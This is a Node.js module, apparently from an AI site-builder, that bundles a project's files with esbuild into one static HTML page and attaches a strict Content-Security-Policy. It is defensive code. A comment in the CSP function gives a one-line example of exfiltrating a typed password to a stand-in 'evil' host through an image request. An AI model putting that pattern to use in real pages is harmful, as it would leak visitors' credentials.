// Turns a project's files into ONE static HTML page for the public /site/:id link.
//
// In the builder, Sandpack bundles the code in the browser. For published sites
// we don't want to depend on that, so esbuild bundles the files on the server
// (it only transforms code, it never runs it). npm packages are not bundled:
// an <script type="importmap"> points them at the esm.sh CDN instead.
import { createHash } from 'node:crypto';
import * as esbuild from 'esbuild';
import { EXTERNAL_RESOURCES } from '../ai/prompts.js';
import { escapeHtml } from '../lib/text.js';
import { resolveImport } from '../lib/files.js';

const REACT_VERSION = '18.3.1';
const ENTRY = '/__entry.js';

// An npm package name with an optional subpath: react-icons/fa, @heroicons/react/24/solid.
const NPM_SPECIFIER_RE = /^(?:@[a-z0-9][a-z0-9._-]*\/)?[a-z0-9][a-z0-9._-]*(?:\/[A-Za-z0-9._@-]+)*$/;
// First path segments esm.sh reserves for special routes (GitHub repos, JSR, build
// APIs ...). Mapping a "package" called gh to esm.sh would load any GitHub file.
const ESM_SH_RESERVED = new Set(['gh', 'jsr', 'pr', 'run', 'tsx', 'build', 'transform', 'stable', 'node', 'x', 'server', 'esm']);
// Import kinds that load JavaScript. CSS url() and @import are left to the CSP.
const JS_IMPORT_KINDS = new Set(['import-statement', 'dynamic-import', 'require-call', 'require-resolve']);

/** Why a bare import specifier can't be published, or null if it's a normal npm package. */
export function badPackageSpecifier(spec) {
  if (!NPM_SPECIFIER_RE.test(spec)) return `'${spec.slice(0, 80)}' is not a valid npm package name`;
  const first = spec.split('/')[0];
  if (ESM_SH_RESERVED.has(first) || /^v\d+$/.test(first)) return `'${spec.slice(0, 80)}' is not an npm package`;
  return null;
}

// JSON inside an inline <script> must not contain "<", or a value like
// "</script><meta ...>" would close the tag and inject HTML.
const scriptSafeJson = (value) => JSON.stringify(value).replace(/</g, '\\u003c');

function importMapFor(specifiers) {
  const imports = {
    react: `https://esm.sh/react@${REACT_VERSION}`,
    'react/': `https://esm.sh/react@${REACT_VERSION}/`,
    'react-dom': `https://esm.sh/react-dom@${REACT_VERSION}`,
    'react-dom/': `https://esm.sh/react-dom@${REACT_VERSION}/`,
  };
  // "*" tells esm.sh to leave the package's own imports (like react) bare, so
  // they resolve through this import map and every package shares one React.
  for (const spec of specifiers) {
    if (!(spec in imports) && !/^react(-dom)?(\/|$)/.test(spec)) imports[spec] = `https://esm.sh/*${spec}`;
  }
  return { imports };
}

/** Bundle the file map. Returns { html, csp }, or throws with a readable message. */
export async function buildSiteHtml({ files, title }) {
  const entry = `import React from 'react';
import { createRoot } from 'react-dom/client';
${files['/styles.css'] !== undefined ? "import './styles.css';" : ''}
import App from './App';
createRoot(document.getElementById('root')).render(React.createElement(App));
`;
  const all = { ...files, [ENTRY]: entry };
  const externals = new Set();

  const virtualFs = {
    name: 'virtual-fs',
    setup(build) {
      build.onResolve({ filter: /.*/ }, (args) => {
        if (args.kind === 'entry-point') return { path: ENTRY, namespace: 'vfs' };
        const isUrl = /^(?:[a-z][a-z0-9+.-]*:|\/\/)/i.test(args.path); // https:, data:, //host ...
        if (isUrl) {
          // Code must come from the project or from npm (through the import map), never a URL:
          // a URL import would load code the security scan never saw.
          if (JS_IMPORT_KINDS.has(args.kind)) return { errors: [{ text: `Importing code from a URL is not allowed ('${args.path.slice(0, 80)}'). Use an npm package name instead.` }] };
          return { path: args.path, external: true };
        }
        if (args.path.startsWith('.') || args.path.startsWith('/')) {
          const hit = args.path.startsWith('/') ? resolveImport(all, '/', `.${args.path}`) : resolveImport(all, args.importer, args.path);
          if (!hit) return { errors: [{ text: `Cannot find '${args.path}' (imported from ${args.importer})` }] };
          return { path: hit, namespace: 'vfs' };
        }
        const bad = badPackageSpecifier(args.path);
        if (bad) return { errors: [{ text: bad }] };
        externals.add(args.path); // npm package -> import map
        return { path: args.path, external: true };
      });
      build.onLoad({ filter: /.*/, namespace: 'vfs' }, (args) => ({
        contents: all[args.path],
        loader: args.path.endsWith('.css') ? 'css' : 'jsx',
      }));
    },
  };

  let result;
  try {
    result = await esbuild.build({
      entryPoints: [ENTRY],
      bundle: true,
      write: false,
      format: 'esm',
      outdir: '/out',
      jsx: 'automatic',
      minify: true,
      logLevel: 'silent',
      plugins: [virtualFs],
    });
  } catch (err) {
    const first = err.errors?.[0];
    const where = first?.location ? ` (${first.location.file}:${first.location.line})` : '';
    throw Object.assign(new Error(`The site has a code error and can't be built: ${first?.text || err.message}${where}`), {
      status: 422,
    });
  }

  const js = result.outputFiles.find((f) => f.path.endsWith('.js'))?.text || '';
  const css = result.outputFiles.find((f) => f.path.endsWith('.css'))?.text || '';
  const resources = EXTERNAL_RESOURCES.map((url) =>
    url.endsWith('.css') ? `<link rel="stylesheet" href="${url}" />` : `<script src="${url}"></script>`,
  ).join('\n');

  const importMap = scriptSafeJson(importMapFor(externals));
  const moduleJs = js.replace(/<\/script/gi, '<\\/script');
  const html = `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8" />
<meta name="viewport" content="width=device-width, initial-scale=1.0" />
<meta name="referrer" content="no-referrer" />
<title>${escapeHtml(title)}</title>
${resources}
<script type="importmap">${importMap}</script>
<style>${css.replace(/<\/style/gi, '<\\/style')}</style>
</head>
<body>
<div id="root"></div>
<script type="module">${moduleJs}</script>
</body>
</html>`;
  return { html, csp: contentSecurityPolicy([importMap, moduleJs]) };
}

const MEDIA_HOSTS = [
  'https://images.unsplash.com',
  'https://plus.unsplash.com',
  'https://picsum.photos',
  'https://fastly.picsum.photos',
  'https://i.ytimg.com',
  'https://cdnjs.cloudflare.com',
].join(' ');

const sha256 = (text) => `'sha256-${createHash('sha256').update(text, 'utf8').digest('base64')}'`;

/**
 * Strict Content-Security-Policy for a published site. Even if malicious code
 * slipped past the scanner, the browser will only run OUR two inline scripts
 * (allowed by their exact SHA-256 fingerprint) plus the trusted CDNs, and the
 * page cannot send data to any server (connect-src 'none', form-action 'none').
 * `sandbox` additionally gives the page an opaque origin (no cookies, no API access).
 */
function contentSecurityPolicy(inlineScripts) {
  return [
    'sandbox allow-scripts allow-forms allow-popups allow-modals',
    "default-src 'none'",
    `script-src ${inlineScripts.map(sha256).join(' ')} https://cdn.tailwindcss.com https://esm.sh`,
    "style-src 'unsafe-inline' https://fonts.googleapis.com https://cdnjs.cloudflare.com", // Tailwind's CDN injects <style> tags
    'font-src https://fonts.gstatic.com https://cdnjs.cloudflare.com data:',
    // Only the image hosts the AI is told to use. "any https:" would let a page send
    // what visitors type to any server, e.g. new Image().src = 'https://evil/?' + password.
    `img-src data: blob: ${MEDIA_HOSTS}`,
    `media-src data: blob: ${MEDIA_HOSTS}`,
    "connect-src 'none'",
    'frame-src https://www.youtube.com https://www.youtube-nocookie.com https://player.vimeo.com https://www.google.com',
    "form-action 'none'",
    "base-uri 'none'",
    "object-src 'none'",
    "frame-ancestors 'self'",
  ].join('; ');
}

// Small in-memory cache: rebuilding on every visit is wasteful.
const cache = new Map();
const MAX_CACHE = 50;

export async function getSiteHtml(project) {
  const key = `${project._id}:${new Date(project.updatedAt).getTime()}`;
  if (cache.has(key)) return cache.get(key);
  const files = Object.fromEntries(project.files.map((f) => [f.path, f.content]));
  const site = await buildSiteHtml({ files, title: project.name });
  if (cache.size >= MAX_CACHE) cache.delete(cache.keys().next().value);
  cache.set(key, site);
  return site; // { html, csp }
}
